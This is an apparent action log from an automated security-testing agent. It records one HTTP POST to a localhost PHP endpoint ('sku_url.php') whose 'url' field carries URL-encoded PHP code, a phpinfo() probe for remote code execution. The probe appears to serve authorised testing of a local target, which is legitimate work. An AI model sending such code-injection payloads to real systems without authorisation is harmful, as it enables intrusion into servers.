# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response body for phpinfo output or direct PHP execution indicators","directly_call_identifier":"test_sku_url_rce_phpinfo_raw","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"url=%3C%3Fphp%20phpinfo()%3B%20%3F%3E","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

